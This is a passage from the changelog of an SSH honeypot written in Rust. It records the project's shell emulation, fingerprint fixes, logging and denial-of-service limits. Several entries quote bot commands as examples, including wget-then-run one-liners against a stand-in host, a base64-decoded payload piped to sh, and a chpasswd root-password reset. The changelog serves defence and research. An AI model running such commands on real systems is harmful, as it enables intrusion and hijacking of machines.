# Changelog

All notable changes to this project are documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

## [0.7.0] - 2027-01-02

### Added
- Demo video recorded and embedded in `README.md` demonstrating interactive shell sessions and live JSON logging.

### Changed
- README and docs corrected to match the code, with a complete quick start, a log excerpt and a diagram of how a session is handled (#125).
- Documentation restructured: `README.md` is now a compact landing page (pitch,
  quick start, layer overview, doc index), and the reference material moved into
  `docs/` — `architecture.md`, `emulation.md`, `configuration.md`, `logging.md`
  and `deployment.md`. Cross-references in `SECURITY.md`, `CONTRIBUTING.md` and
  the PR template point at the new pages.
- `russh` bumped from 0.63.1 to 0.63.3, which raises the minimum supported Rust
  version to 1.89. CI, `Cargo.toml`, the `Dockerfile` and the docs are updated
  to match.
- `russh` bumped to 0.65.0; the public-key handler now takes the new
  `VerifiedPublicKey` type. Behavior is unchanged: the key fingerprint is still
  logged and the key is still rejected in favor of password auth.
- An ECDSA (nistp256) host key is now generated next to the Ed25519 and RSA
  keys, as on a stock Debian install, and appears as
  `/etc/ssh/ssh_host_ecdsa_key.pub`. Existing sensors create it on their next
  start; their Ed25519/RSA fingerprints and their persona (machine-id, MAC,
  addresses, hardware) are unchanged.
- `auth.mode = "accept_after"` counts passwords per source address instead of per
  connection, and a login that was accepted once keeps working. Bots that try
  one password per connection never got in with the reference config (#118).
- The reference config (`deploy/mimic.toml`) sets `retention_days = 30`. It
  shipped without retention, so logs grew until the disk was full (#106).
- Internal clean-code refactor with no intended behavior change: source comments
  removed, large modules split into `commands/{fs,text,net,system}/`,
  `network/ssh/`, `vfs/snapshot/` and `logging/event/`, duplicated code moved
  into shared helpers (#96, #105).

### Fixed
- `ln -s` refuses a target longer than 4095 bytes, as on Linux (#145).
- An unfinished upload is no longer lost when the client starts a second SFTP or
  SCP transfer on the same channel (#145).
- SFTP requests are all answered when the replies to one packet pass 1 MiB. The
  rest used to wait until the client sent more (#145).
- `MIMIC_RESET_WINDOW=0` made the daily reset script crash. It now means no delay
  (#143).
- `sh` and `bash` ran the random bytes of a file left by `wget` or `curl` as
  command lines. They now refuse binary data as on Debian 12 (#137).
- A malformed arithmetic expansion could end the session of the client that
  typed it (#137).
- Shell basics that failed on the first commands of common droppers (#122):
  - Commands work by path (`/bin/ls`, `/bin/busybox wget`), and an executable
    script runs as `./x.sh`. Both were `command not found`.
  - `sh -c 'a; b && c'` ran only the first command and passed it the rest as
    arguments. It now runs the whole line and logs each command.
  - A script or `sh -c` no longer changes the directory of the session, and
    `exit` inside it no longer closes the session.
  - Variable assignments, `~`, globs and `**` in arithmetic are supported.
  - `busybox` answers an unknown applet with `applet not found`.
  - `wget` and `curl` print their progress to stderr instead of stdout.
- Files written or uploaded over one channel were gone in the next channel of
  the same connection. They now last for the whole connection
  (#118).
- Any offered public key was answered with "Server accepts key" and rejected
  only after the signature, and from then on just `password` was offered. Keys
  are now rejected when offered, and every rejection names
  `publickey,password`, as sshd does (#118).
- Gaps in what a session leaves behind as evidence (#117):
  - An SCP upload cut off by a disconnect or timeout was lost without a trace.
    The part that arrived is now quarantined and logged, as SFTP already did.
    `upload` events carry a new `interrupted` field for both.
  - An SFTP client that overwrote or wrote out of order got a `sha256` and
    `size` that did not match the stored file.
  - `client_banner` was logged only after a login. It now covers every client,
    including scanners that never authenticate or do not speak SSH.
  - `docs/logging.md` called the key field `fingerprint`; it is
    `key_fingerprint`.
- Fingerprinting tells that set the emulation apart from a real
  `OpenSSH_9.2p1 Debian-2+deb12u3` host (#108):
  - `sleep` returned instantly. It now holds the reply back for the requested
    time, on an async timer, capped at 30 s per submitted line and at the
    session deadline. Input (including `^C`) is not read during the wait.
  - `$$` was 1337 in every session on every sensor. The shell PID now derives
    from the persona and the session, so it differs between sensors and rises
    from one session to the next; `ps`, `netstat` and `ss` follow it.
  - Uptime started at the same 2 days 3:21 on every sensor. The starting uptime
    (1 to 90 days) now derives from the persona.
  - The advertised algorithms now match that sshd's `KEXINIT` in content and
    order: `diffie-hellman-group-exchange-sha256`,
    `diffie-hellman-group18-sha512` and `aes128-gcm@openssh.com` added,
    `ext-info-s` and plain `zlib` dropped, host key algorithms reordered to
    `rsa-sha2-512,rsa-sha2-256,ecdsa-sha2-nistp256,ssh-ed25519`. Still missing,
    because russh does not implement them:
    `sntrup761x25519-sha512@openssh.com` and the `umac-*` MACs.
  - `df -h` printed procps-style `Gi`/`Mi` suffixes; it now prints coreutils'
    `G`/`M`, rounded up.
  - `ls -l` could show groups (`shadow`, `utmp`) and a bare gid (`5`) that
    `/etc/group` did not list. `/etc/group` now carries the full Debian base
    set, including every primary group `/etc/passwd` refers to.
  - `dmesg` reported a fixed CPU and memory size, and `mount` fixed tmpfs
    sizes; all follow the persona now, as `free`, `top` and `df` already did.
- `netstat` and `ss` no longer hard-code the sshd PID, port and addresses. The
  session sshd PID now matches `ps` (it was 604 in `netstat` and 1340 in `ss`),
  the local address is the persona IP that `ip addr` shows, and the port and
  peer come from `SSH_CONNECTION`.
- The event catalogue said "sixteen event types" while listing seventeen, and the
  line-syntax table row broke its own rendering with unescaped `|` characters.
- `top`'s `MiB Mem` header was a fixed 1993.4 MiB and disagreed with `free`,
  `/proc/meminfo` and `lscpu` on any persona with a different RAM size. All
  four now read the same persona figures (#103).
- `sed` panicked on an `s` command with a multibyte delimiter such as
  `s√a√b√`; such delimiters now work (#102).
- `ping -c 0` underflowed its timing arithmetic and printed a NaN average. It
  now fails as real ping does, with `ping: bad number of packets to transmit.`
  and exit status 2 (#101).
- The shipped systemd unit could not start with the shipped config:
  `ProtectSystem=strict` left the config's `/data` paths read-only. The unit
  now binds its writable `StateDirectory` onto `/data` (#106).

### Security
- Several ways for a logged-in client to fill memory or hold up other sessions
  are closed (#145):
  - The SFTP requests or SCP files in one packet share a time limit of 2 s, and
    expensive ones run off the async worker. If more are left after that, or if
    the SFTP replies to one packet pass 8 MiB, the channel is closed.
  - SFTP and SCP uploads are stored one at a time. One small packet could make
    the sensor hold many of them in memory.
  - Open SFTP directory listings share 16 MiB per session. They were not limited.
  - Names and paths have limits: 4095 bytes for an SFTP path, 255 bytes for an
    SCP name, 256 characters for the name of a variable the client sends. A
    renamed file counts its new name towards the 8 MiB of the virtual filesystem,
    and a copied symlink its target.
  - A client that asks for packets or a window smaller than 256 bytes gets no
    channel. Output sent in tiny packets took many times its size in memory.
  - The command line that `vi` opens with `:` is limited to 4096 bytes.
  - Data that arrives on a channel the sensor has already closed no longer runs
    as shell input.
- The daily reset failed for good once the quarantine held about 23,000 files, so
  uploads were never wiped and the honeypot was never restarted (#143).
- Terminal input can no longer use CPU time without a limit (#141):
  - History search (Ctrl-R) is much cheaper, shares the time limit of Tab
    completion and runs off the async worker.
  - Lines that are still waiting when `max_session_secs` is reached no longer
    run, and a session that does not end by itself is dropped 5 s later.
  - Tab completion no longer extends a line past 4096 bytes.
- Tab completion now has a time limit of its own and runs off the async worker,
  so it can no longer tie up the CPU or hold up other sessions (#135).
- Path lookups through symlinks now have a fixed total limit and respect the
  2 s limit per line, so a single one can no longer tie up the CPU (#132).
- `russh` updated to 0.67.1, which fixes several denial-of-service bugs (#126).
  Clients can no longer request repeated key exchanges before they log in
  (GHSA-h769-3ghw-f874), and Diffie-Hellman exchanges cost far less CPU
  (GHSA-p6g7-g6hw-gpm6). Memory held for channel opens during a re-key is now
  bounded (GHSA-hh72-x7wx-rm77).
- One submitted line can no longer stall the sensor or exhaust its memory and
  disk (#116):
  - A line is cut off after 2 s of run time. The dispatch budget counted
    commands, not their work, so one line reading a large file many times could
    block every session. Commands now also run off the async worker.
  - `cat`, `head`, `ls`, `du`, `grep` and `tar` stop buffering once their output
    can no longer be used, instead of building it in full and truncating it.
  - Events recorded while a line runs are capped at 4096 bytes per text and
    1 MiB per line; `captures_dropped` reports what did not fit.
  - New `logging.max_total_bytes` stops file logging at a total size and logs
    `log_file_cap`. The reference config sets 2 GiB.
- Long lines inside a script no longer get around the per-line limits (#124).
  Lines that are too long or too costly to parse are refused, variable values
  count towards the 1 MiB a line may splice into itself, and expansion,
  redirects, file name patterns and `find` respect the 2 s limit.
- `curve25519-dalek` updated to 5.1.0 to fix RUSTSEC-2026-0620 (wrong scalar
  multiplication results in the AVX-512 backend), and `sha2` updated from the
  yanked 0.11.2 to 0.11.3 and `pin-project-lite` from the yanked 0.2.17 to
  0.2.19.
- Shell, exec, screen and SCP output queued for a peer that is not reading it is
  bounded (#107). A client that withheld its SSH window, or sent one packet of
  lines with large output, could grow russh's unbounded per-channel queue until
  the process hit its memory limit and every session died with it. Output
  written since the queue was last seen empty is now counted, each write with a
  fixed overhead so that one-byte echoes cannot hide their queue cost, and the
  connection is dropped past 8 MiB. A new channel is refused while a closed one
  still has output queued, which also stops SFTP replies from stacking up
  across channels.
- Findings from the security review of the emulation and network layers (#106):
  - A long run of `-`/`+` signs inside `$(( ))` recursed once per sign and
    overflowed the stack, aborting the whole process. The run is now consumed
    iteratively.
  - `sh` calling itself several times per line fanned out exponentially, since
    the nesting cap bounds depth but not breadth. A per-line budget of 100,000
    dispatches now bounds it.
  - Memory paths that bypassed the output cap are bounded: `xargs` stderr,
    `awk` field rendering, `sed` with stacked `-e` expressions and over-long
    variable names in `env`. VFS node names and symlink targets now count
    toward the 8 MiB content ceiling.
  - A client that pipelined SFTP reads while withholding its window grew the
    outbound queue without limit. SFTP replies are held in a buffer of known
    size until russh's queue has drained, and the channel is closed past 8 MiB.
  - The escape-guard test missed `tokio::{…}` and `use … as` imports; it now
    scans whitespace-stripped source and covers both forms.
  - The global quarantine cap is reserved atomically instead of
    check-then-add, and the async quarantine write no longer blocks on
    `sync_all()`.
  - Unicode bidi and isolate controls and U+2028/U+2029 are escaped in logged
    strings.
  - The per-source connection cap keys IPv6 peers on their /64 prefix, so one
    host cannot rotate addresses inside its own prefix to evade it.
    IPv4-mapped peers keep per-address caps.
- VFS tree depth is capped at 128 levels (enforced on create and on `mv`). A
  ~1,500-level `mkdir` chain walked by `tar`, `find` or `du` could overflow the
  stack and abort the whole process; `mkdir -p` and `mv` now report the refusal.
- Connections that have not logged in within 120 s are disconnected (sshd's
  `LoginGraceTime`) and logged as `login_timeout`, so a few sources can no longer
  hold every connection slot unauthenticated for the full session lifetime.
- `crypto-bigint` (0.7.5 → 0.7.10) and `ctutils` (0.4.2 → 0.4.6), pulled in via
  `russh`'s key and cipher stack, updated for non-constant-time operations
  (RUSTSEC-2026-0387, RUSTSEC-2026-0385).
- `russh` 0.65.0 fixes a pre-authentication stack overflow from nested OpenSSH
  certificates (GHSA-3hm4-p7h4-rvwp) and a channel stall when a peer declares a
  zero maximum packet size (GHSA-fw5c-8223-6h42).
- No security advisory is accepted as an exception any more (#137): `rsa` 0.10.0
  fixes RUSTSEC-2023-0071.

## [0.6.0] - 2026-08-30

### Added
- `vi` and `nano`: read-only screen-holding stubs that show the target file (or a blank buffer) and hold the terminal until the client quits — `vi`'s `:q`/`:q!`/`:wq`/`:x`, `nano`'s Ctrl-X. `Shell::screen` (the type `top` already held the terminal with) is generalised into a `Screen` enum so any full-screen command can take it.
- `nc -l PORT` now holds the terminal until Ctrl-C or disconnect, using the same generalised screen hold, instead of returning immediately — closing the tell on an interactive channel that a real blocking listener does not have.
- `md5sum` and `sha1sum` digest utilities, allowing malware droppers that verify payload hashes with legacy checksums to complete without failing early on exit 127.
- Dynamic virtual files in VFS (`/proc/uptime` and `/proc/loadavg`): `/proc/uptime` now dynamically computes uptime at read time instead of remaining a static snapshot string, defeating sleep-and-reread honeypot fingerprinting.
- `/usr/bin`/`/usr/sbin` density: 400 real Debian 12 binary names (up from
  109), sourced from packages.debian.org filelists for coreutils, util-linux,
  procps, iproute2, e2fsprogs, gzip, bzip2, xz-utils, less, nano, man-db,
  debianutils, net-tools, openssh-client, bind9-dnsutils, ncurses-bin and
  libc-bin, plus their packages added to the fake `dpkg -l` database. Most of
  these are listed but not emulated — `ls /usr/bin` and tab completion now
  show what a real Debian 12 box would, without claiming to emulate all 400.
  A listed-but-unimplemented name returns exit 0 with no output, the real
  ENOEXEC-into-`/bin/sh` outcome for the zero-byte file it actually is in the
  VFS, not an invented error. `/proc/self` and numbered PID directories, and
  `/etc` density, are known follow-ups, not covered by this change.
- `awk`/`mawk`, `nc`/`netcat`, `stat`, `du`, `ln`, `chown`/`chgrp`, `python3` and
  `perl`. A pipeline dies at its first `command not found`, so `awk`'s absence
  hid everything downstream of it; the rest are ordinary recon and persistence
  plumbing that used to end a session early.
- `nc` and a `python3`/`perl` one-liner that reaches for the network record the
  endpoint as a `download` event, alongside `wget` and `curl`. One query now
  recovers every remote host a session named.
- `mawk`, `netcat-openbsd` and `perl-base` in the fake package database, so
  `dpkg -l` agrees with what `/usr/bin` holds.
- `log_retention_pruned` event, emitted when the retention sweep deletes rotated
  log files.
- Every event carries the ECS classification fields `event_kind`,
  `event_category`, `event_dataset` and `ecs_version`. They were previously
  synthesised by the Filebeat recipe in `README.md`, which helped only Elastic
  users and kept the values in each operator's shipper config rather than in the
  sensor that knows them.
- `.github/dependabot.yml` for weekly, grouped Cargo and GitHub Actions version
  bumps — `cargo-audit`/`cargo-deny` in CI already catch advisories, this
  covers routine updates. Issue templates (bug report, feature request, and a
  config that points security reports at Private Vulnerability Reporting
  instead of a public issue) and a PR template checklisting the gates
  `CONTRIBUTING.md` already documents.
- `CONTRIBUTING.md`, documenting the two conventions that were defined only in
  a gitignored file: the build-enforced module boundary — and why it is a test
  rather than a review rule — and the `// ponytail:` marker for deliberate
  emulation shortcuts.
- A top-level `LICENSE` stating the dual MIT/Apache-2.0 grant, which GitHub was
  reporting as Apache-2.0 alone.
- `SECURITY.md` gains one table of every attacker-driven bound — value, file,
  and what it protects. They were spread across eight files, which is why the
  one gap that did exist was hard to notice.
- `README.md` gains Splunk `props.conf`/`inputs.conf` and Filebeat/ECS
  ingestion recipes, a table of all fifteen event types with their levels, and
  the two caveats that silently produce wrong dashboards rather than errors:
  correlate on `boot_id` + `session_id` rather than `session_id` alone, and
  `connection_rejected` carries no `session_id` to join on.
- Text-processing commands: `base64`, `sed`, `cut`, `tr`, `sort`, `uniq`,
  `xargs`, `tee`, `rev`, `nl`, `seq`, `basename`, `dirname`, `printf`,
  `sha256sum`, `sha512sum`. A pipeline dies at its first `command not found`, so
  their absence hid everything downstream of them —
  `echo <b64> | base64 -d | sh` is the dominant payload-delivery idiom in SSH
  botnets and previously stopped at step one.
- Account and persistence commands: `passwd`, `chpasswd`, `useradd`/`adduser`,
  `userdel`/`deluser`, `groupadd`/`addgroup`, `getent`, `systemctl`, `service`,
  `chattr`, `lsattr`, `nohup`, `sleep`, `killall`, `pidof`, `pgrep`, `sync`,
  `nologin`. `echo 'root:pass' | chpasswd` is the most common post-access action
  in SSH botnet telemetry; the new secret is captured as credential data.
- `command` events for each line of a script `sh` ran, with `source: script`
  and the line's exit status. A `command` event is emitted per line the client
  submits, so a dropped script's body would otherwise show as one
  `sh /tmp/x.sh` entry and nothing of what it did.
- `sh`/`bash` runs a script operand and piped stdin, not only `-c`. The
  `wget` → `chmod +x` → run sequence previously captured the download and not
  one byte of what the script would have done.
- `passwd` prompts for the new secret twice with echo suppressed, over the same
  mechanism `su` uses.
- Every event carries `boot_id`, and `src_ip`/`src_port` alongside `peer`.
  `session_id` restarts at 1 each boot, so correlating on it alone silently
  merged unrelated sessions across a restart; CIM and ECS both want the peer
  typed and split.
- `command` events record how the line arrived (interactive, exec, pipe,
  heredoc) and its exit status — close to a bot/human classifier, and the field
  that names which commands are worth emulating next.
- Public-key attempts log the offered key's fingerprint, and the client's SSH
  version banner is recorded at first channel open.
- Per-deployment hardware identity: machine-id, CPU, RAM, disk, MAC and IP are
  derived from a seed hashed from the sensor's own host key, so they are stable
  across restarts but differ between sensors.
- `/etc/ssh/sshd_config`, `/etc/ssh/ssh_config`, `/etc/apt/sources.list`,
  `/dev/pts/0` and the deployment's real public host keys. Each closed a
  one-command self-contradiction: the box hosted an sshd with no config, ran
  `apt update` against no sources list, and named a pty in `tty` and `$SSH_TTY`
  that `ls` said did not exist.

### Changed
- `which`/tab completion now resolve against the listed `/usr/bin`/`/usr/sbin`
  set instead of the runnable command registry, so `which gzip` and
  Tab-completing `gzip` both work even though `gzip` isn't wired into
  dispatch — matching what `ls /usr/bin` already showed.
- `auth_attempt` with `accepted: true` and `upload` are logged at `WARN` instead
  of `INFO`. A login that worked and a payload that landed are not the same
  urgency as a connection opening, and without the split an operator needs a
  lookup table to route alerts. Everything else keeps its level.
- The Filebeat recipe in `README.md` renames the ECS fields instead of adding
  them, so the shipper config cannot drift from what the sensor emits.
- `README.md` carries a CI status badge, and its documented event samples and
  command table match what the code now emits and serves.
- CI's format check is blocking rather than `continue-on-error`.
- `Dockerfile` no longer strips a binary that `[profile.release]` already
  stripped.
- `MaxAuthTries` is 6, matching Debian, rather than russh's default of 10.
- `pty-req`'s `TERM` and dimensions and accepted `LANG`/`LC_*` values are
  applied to the session. `echo $TERM` returning a terminal the client never
  asked for was a one-command tell, and Debian's stock client sends `LANG` by
  default.
- Response latency scales with output size instead of a flat uniform 2–18 ms,
  which had zero correlation with the work done.
- The five operational events emitted as ad-hoc `tracing` macros moved into
  `event.rs` so they carry the same fields as every other event.

### Fixed
- SFTP decoder returns `SSH_FX_BAD_MESSAGE` (status 5) on truncated or malformed
  packets rather than silently falling back to default values.
- `grep` accepts the flags real grep accepts. `-q`, `-l`, `-w`, `-o`, `-s`,
  `-h`/`-H`, `-e` and the matcher-selecting `-E`/`-F`/`-G`/`-P` previously
  hard-errored with `invalid option`, so `grep -q pattern file && …` — a
  scripting staple — stopped an attacker's pipeline where a real box would have
  run it.
- `mkdir`, `touch` and `cp` report `No space left on device` at the VFS node cap
  instead of exiting 0 on a file that never appears.
- A script's lines no longer overwrite each other's captures. `Shell::execute`
  clears them on entry, so a two-stage dropper logged only its second fetch.
- `pidof`, `pgrep` and `killall` match the executable name the way `/proc/comm`
  does, so `pidof sshd` finds the `sshd: /usr/sbin/sshd -D [listener]` entry
  that `ps` prints.

### Security
- Global quarantine disk quota (`quarantine_max_total_bytes`): bounds total real-disk storage usage across all concurrent and sequential sessions, preventing multi-connection disk exhaustion. Emits `quarantine_global_cap` when the limit is reached while continuing in-memory VFS mirroring.
- Central forensic log field sanitisation: non-printable control characters (including ANSI escape sequences, bell, backspace, and NUL bytes) in attacker-controlled strings are hex-escaped to prevent terminal injection attacks on log viewers and SIEM operators.
- `SECURITY.md` documents that `python3`/`perl` emulate the invocation only and
  never evaluate a payload, and extends T1/T4 and the fake-networking section to
  cover `nc` and the interpreters. The claims were already true of the code; a
  reader had no way to confirm it from the document.
- `logging.retention_days` now means days. It was passed straight to
  `tracing-appender`'s `max_log_files`, which counts *files* — the two coincide
  only while the process runs every single day, so a sensor that was down for a
  week came back holding files older than the configured window, with captured
  credentials in them in cleartext. Rotated files are now deleted by
  modification time, swept at startup and hourly while running, with the file
  count kept as an in-process backstop. Only this appender's own
  `mimic.<date>.jsonl` files are eligible, so pointing `logging.dir` at a
  populated directory cannot delete anything else.
- Uploads are no longer materialised in a directory other than the one the
  `upload` event reports. `Vfs::mkdir_p` returned the last ancestor that did
  exist when the node cap stopped it from creating the rest of the chain, so an
  attacker who filled the arena could make the emulated filesystem and the
  forensic record disagree about where a payload landed. It now returns
  `Option<NodeId>`; the SFTP and SCP paths skip the mirror rather than write to
  the wrong place, and SCP logs the path the attacker asked for.
- `SECURITY.md` no longer claims fuzz testing of the line editor. There is no
  `fuzz/` target, no `cargo-fuzz`, and no property-testing dependency; the T3
  mitigation now names the unit tests that do exist. Every other claim in that
  document checks out against the code, which is exactly why one that does not
  is costly — a reader who verifies it starts doubting the rest.
- `SECURITY.md` T11 scopes the `0600`/`0700` at-rest protections to Unix
  deployment targets. The `#[cfg(not(unix))]` fallbacks write with default
  permissions, and the claim was unqualified.
- SFTP writes are bounded by a per-session byte budget. `SSH_FXP_WRITE` used to
  grow a handle's buffer to cover the client's declared offset, so a ~30-byte
  packet writing one byte at `max_upload_bytes - 1` allocated the whole buffer;
  with 64 handles per session that reached roughly 2 GiB from a single source IP
  at stock settings. Opening a read handle is charged against the same budget,
  because it copies the file eagerly.
- SFTP `feed()` stops accumulating responses past 1 MiB. Unprocessed input stays
  buffered for the next call, so nothing is lost.
- Uploads interrupted mid-transfer are captured instead of discarded. Draining
  ran only from `channel_eof`, which needs a clean half-close, so a transfer cut
  short by the session watchdog, the idle timeout, or a TCP reset produced no
  `upload` event, no quarantine write, and no hash. All teardown paths now drain
  through `Drop`, the only hook guaranteed to run.
- Quarantine writes stage to `<sha256>.partial` and rename into place. A write
  that failed partway previously left a truncated file under a valid hash name,
  and every later upload of the same payload reported that corrupt file as
  stored.
- SIGTERM returns from the accept loop so the logging guard flushes on the way
  out. `docker restart` and `systemctl restart` previously discarded whatever
  the file appender still held — daily, since `deploy/daily-reset.sh` restarts
  the container.
- `auth.accept_after` is range-checked to `1..=6`. `0` silently meant
  `accept_all`, and a value above russh's auth limit meant the honeypot could
  never grant a shell at all.
- SCP filenames have control bytes stripped *before* `..` is collapsed, not
  after. `".\0."` holds no literal `..`, so it survived the collapse and the
  trailing filter then produced exactly `..`.
- `tests/escape_vectors.rs` also rejects brace-grouped `std::{…}` imports and
  `std::env`. `use std::{fs, process};` contains neither `std::fs` nor
  `std::process`, so it defeated every existing entry; reading the real process
  environment is host information leakage that the test never covered.
- Text-processing commands bound their own allocations rather than relying on
  the dispatch cap, which only trims a result already paid for: filter input is
  capped at 1 MiB, `tr` bounds set expansion (two characters of argument could
  expand to 1.1 million), `sed` bounds a growing substitution both per line and
  across lines, and `sh` bounds how many lines of a script it will run.

## [0.5.0] - 2026-08-23

### Added
- SFTP subsystem (version 3) support: accepts SFTP sessions for file uploads,
  downloads, directory listings, and filesystem operations, quarantining uploaded
  payloads and recording structured `subsystem_request` and `upload` events.

### Fixed
- `deploy/mimic.toml` described the quarantine store as SCP-only. SFTP uploads
  land in it too, so the shipped reference config now says so.

### Security
- Positional parameter expansion: `$#` now expands to `0`, `$0` to `-bash`,
  `$1`..`$9` to empty string, and `${#}`/`${0}`/etc. behave consistently with
  login shell semantics. Previously `echo $#` printed `$#`, advertising a fake
  shell to automated scripts probing argument counts.
- `exit [N]` and `logout [N]` now propagate their exit status and preserve the
  preceding command's exit code (`shell.last_status`) when called with no
  operand. Bare `exit` and `false; exit` previously both reported 0. Non-numeric
  operands report bash's `numeric argument required` error with status 2.
- `ls` now supports `-d` and `--directory` to list directories themselves rather
  than their contents. `ls -ld /tmp` previously failed with `ls: invalid option -- 'd'`,
  revealing the shell as fake to standard reconnaissance commands.
- Commands now keep stdout and stderr apart instead of merging them into one
  stream. An `exec` channel without a PTY sends errors as `SSH_EXTENDED_DATA_STDERR`
  the way a real sshd does, so `ssh host nosuchcmd 2>/dev/null` is silent where it
  previously still printed `-bash: nosuchcmd: command not found`; a channel with a
  PTY still sends one merged stream, because a real terminal has only one. Command
  substitution captures stdout alone, so `echo $(ls /nosuch)` reports the error to
  the terminal and echoes an empty argument rather than folding the error into the
  value. A pipeline carries only stdout onward, so `cat /nosuch | wc -l` prints the
  error and counts `0` instead of counting the error. `>` and `2>` now route each
  stream independently rather than picking one by exit status, and both descriptors
  of `> f 2>&1` share the file rather than the second truncating the first. The
  1 MiB output cap is shared between the two streams, so splitting output across
  them does not double the ceiling. `2>&1` still merges the two when stdout is
  the terminal, so `cmd 2>&1 | grep` sees the error, while `2>&1 > f` and
  `> f 2>&1` stay different from each other as bash's left-to-right ordering
  makes them. `grep -r` now reports an unreadable file on stderr rather than
  mixing the message into its matches.
- A shell channel that asked for no terminal (`ssh -T host < script`) no longer
  runs the line editor over its input. Real bash finds a pipe on stdin and runs
  non-interactively, so it emits no prompt, no echo of the line, and none of the
  `\x1b[K` erase sequences redrawing a line needs; the previous behaviour sent
  all three plus a `Last login` banner, which is a tell for anything scripting
  the session rather than typing into it. `logout` is likewise only printed by an
  *interactive* login shell, so `ssh host exit` and a piped session now exit
  silently while still reporting their status. The MOTD still arrives on both
  paths, since it comes from the PAM session rather than the terminal.
- `top` now holds the terminal and repaints every three seconds until `q`, the
  way real `top` does, instead of printing one snapshot and returning to the
  prompt. The header's clock and uptime advance with each repaint, and Ctrl-C
  quits like any foreground job. Batch mode (`-b`), an iteration count (`-n`), a
  pipe, a redirect, a command substitution, and any channel without a terminal
  all still get the one-shot dump — the same cases real `top` prints once for.
- A command substitution's stdout is a pipe, so commands that format differently
  off a terminal now do so inside one: `$(ls)` gives one name per line, as bash
  does, where it previously used the column layout.
- Here-documents (`cat << EOF`) are now collected and fed to the command as its
  stdin, instead of falling through as literal arguments. Dropping a script with
  `cat << EOF > /tmp/x` is one of the most common things a bot does, and it
  previously created nothing and lost the payload. `<<-` strips leading tabs, a
  quoted delimiter (`<< 'EOF'`) takes the body literally while an unquoted one
  expands it, and the rest of the line — redirects, pipes, chaining — still
  applies. Under a PTY the body is collected behind bash's `>` continuation
  prompt; over a pipe it is simply the lines that follow. A document that never
  closes ends at end-of-input with bash's warning, so `ssh host 'cat << EOF'`
  returns instead of hanging. The whole document, opening line and body
  together, is recorded as one `command` event — the body is the payload, so a
  capture holding only the `cat` would be worth little.

## [0.4.0] - 2026-08-22

### Added
- Output redirection. `echo '#!/bin/sh' > /tmp/x`, `>>`, `2>`, `&>`, and `2>&1`
  now write the command's output into the virtual filesystem instead of handing
  the operator and target to the command as arguments. Dropping a script with
  `echo … > file` is one of the most common things a bot does, so the old
  behaviour both broke the illusion (`echo x > /tmp/f` printed `x > /tmp/f` and
  created nothing) and lost the payload from the capture. A redirected stage is
  not a terminal, so `ls > f` writes one name per line; `> /dev/null` discards;
  and a target that cannot be opened reports bash's own text
  (`-bash: /nope/f: No such file or directory`, `Permission denied`,
  `Is a directory`, `ambiguous redirect`) without running the command.
- Pipes. `cat /etc/passwd | grep root | wc -l` now runs as a pipeline: each
  stage's output becomes the next stage's stdin and only the last stage's
  output is shown. `cat`, `grep`, `head`, `tail`, and `wc` read that input when
  they are given no file operand, exactly as they read real stdin; a stage that
  ignores stdin (`ls`, `whoami`, …) behaves as it would in a real pipeline. The
  previous behaviour dumped the first command's full output and then reported
  `cat: |: No such file or directory` — recognisable at a glance, and it
  advertised the shell as fake to anyone who piped anything.
- Command separators: `;`, `&&`, and `||` now split a line into commands that
  run in order, with `&&`/`||` gated on the previous exit status. Bot payloads
  are almost always one-liners (`cd /tmp; wget http://x/a; chmod +x a; ./a`);
  each segment used to be handed to the first command as arguments, so the line
  produced `cat: |: No such file or directory`-style nonsense and nothing after
  the first segment was ever captured. Operators inside quotes, or escaped, stay
  literal, and splitting happens before variable expansion — so a `;` arriving
  in a variable's value is data, not an extra command.
- `bash`/`sh`: `-c LINE` runs the line (how bot payloads usually arrive), and a
  bare invocation behaves like an interactive subshell. `scp` as an interactive
  command: local copies work, and a `host:path` operand fails the way an
  unreachable peer would — the binary has to exist, since SCP uploads to this
  host succeed.
- Nested commands (`sudo`, `sh -c`) are capped at 16 levels, so a deeply nested
  line is refused with bash's `fork: retry` error instead of recursing toward a
  stack overflow that would abort the whole daemon.

### Fixed
- `README.md` described `accept_after` off by one — it said the first N attempts
  are rejected, when `accept_after = N` rejects N−1 and accepts the Nth.
  `deploy/mimic.toml` already had it right; an operator following the README
  would have configured one more failed attempt than they wanted.
- A truncated SCP upload logged the SHA-256 of the stored prefix while reporting
  the full `size`, so the recorded hash matched neither the payload the attacker
  sent nor anything in an IOC feed. The whole body is now hashed as it streams
  in (it was already being read to keep the protocol in sync): `sha256` is the
  complete payload, and the new `stored_sha256` field is the quarantined
  content — the quarantine filename, and identical to `sha256` unless
  `truncated` is set.
- `Ctrl-Y` did nothing although the README advertises kill/yank keys: text taken
  by `Ctrl-U`, `Ctrl-K` or `Ctrl-W` was discarded instead of kept. The last kill
  is now reinserted at the cursor and survives the yank, so it can be pasted
  more than once, as readline does.
- The `stored_path` in an `upload` event mixed `/` and `\` separators on Windows
  (`C:/data/quarantine\a3f…`), so the one field pointing at the captured file
  could not be matched or joined the way the README showed it. Quarantine paths
  are now logged with `/` throughout, and the README's example shows the full
  path it actually carries.

### Security
- Command substitution. `$(…)`, backticks and `$((…))` were echoed back
  literally, so `echo $(whoami)` printed `$(whoami)` — a one-command check that
  identifies the shell as fake, and one that hides the payload of anything
  written as `$(wget http://x/a)`. The body now runs as a command line of its
  own — separators, pipes, redirections and `#` comments inside it belong to it,
  not to the line around it — and its output is spliced back in with trailing
  newlines stripped, splitting into words only where bash would. `$((…))`
  evaluates 64-bit integer arithmetic with the usual precedence, parentheses,
  comparisons, and names read from the environment. A substitution runs in a
  subshell: `cd`, `export` and `su` inside one no longer leak into the session,
  it cannot log the session out, and what it captured (a `wget` inside `$(…)`)
  is recorded alongside the rest of the line's. Both new recursions are bounded
  — nesting reuses the command-nesting cap, since the descent happens during
  expansion before any command is dispatched, and a per-line budget bounds the
  total output a line can splice into itself, so hundreds of substitutions of a
  large file cannot multiply the 1 MiB output cap.
- Variable expansion now respects the quoting around it, and what a variable
  holds is treated as data rather than as more shell source. `echo "it's
  $USER"` printed `it's $USER`, because the apostrophe inside double quotes was
  read as opening a single-quoted string that suppressed the expansion;
  `echo \$USER` printed the username where bash prints `$USER`; and a value
  containing a quote or a backslash was re-parsed as syntax, so a variable
  holding `a'b` echoed as `ab`. Each is a two-command check against any real
  shell. Values are now escaped on the way into the tokenizer, which only ever
  adds a backslash in front of a quote or backslash — never whitespace and
  never a `$` — so an expanded value still cannot introduce a word boundary, a
  further expansion, or a command separator. Word splitting is unchanged: an
